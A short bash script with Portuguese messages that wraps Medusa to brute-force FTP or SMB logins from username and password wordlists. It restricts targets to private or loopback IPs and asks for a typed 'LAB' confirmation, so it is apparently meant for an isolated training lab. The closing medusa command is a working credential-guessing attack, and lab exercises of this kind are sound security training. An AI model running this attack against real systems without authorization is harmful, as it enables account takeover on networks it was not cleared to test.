#!/usr/bin/env bash
set -euo pipefail

if [[ $# -ne 4 ]]; then
  echo "Uso: $0 <ftp|smbnt> <IP_PRIVADO_DO_ALVO> <usuarios.txt> <senhas.txt>"
  exit 2
fi

SERVICO="$1"
ALVO="$2"
USUARIOS="$3"
SENHAS="$4"

if [[ "$SERVICO" != "ftp" && "$SERVICO" != "smbnt" ]]; then
  echo "Erro: serviço permitido neste laboratório: ftp ou smbnt."
  exit 2
fi

python3 - "$ALVO" <<'PY'
import ipaddress
import sys

valor = sys.argv[1]
try:
    ip = ipaddress.ip_address(valor)
except ValueError:
    print("Erro: informe um endereço IP válido.")
    raise SystemExit(2)

if not (ip.is_private or ip.is_loopback):
    print("Erro: o alvo precisa ser um IP privado da rede isolada do laboratório.")
    raise SystemExit(2)
PY

if [[ ! -f "$USUARIOS" || ! -f "$SENHAS" ]]; then
  echo "Erro: arquivo de usuários ou senhas não encontrado."
  exit 2
fi

echo "Serviço: $SERVICO"
echo "Alvo do laboratório: $ALVO"
read -r -p "Digite LAB para confirmar que este é o ambiente isolado: " CONFIRMACAO

if [[ "$CONFIRMACAO" != "LAB" ]]; then
  echo "Execução cancelada."
  exit 1
fi

medusa -h "$ALVO" -U "$USUARIOS" -P "$SENHAS" -M "$SERVICO" -t 2
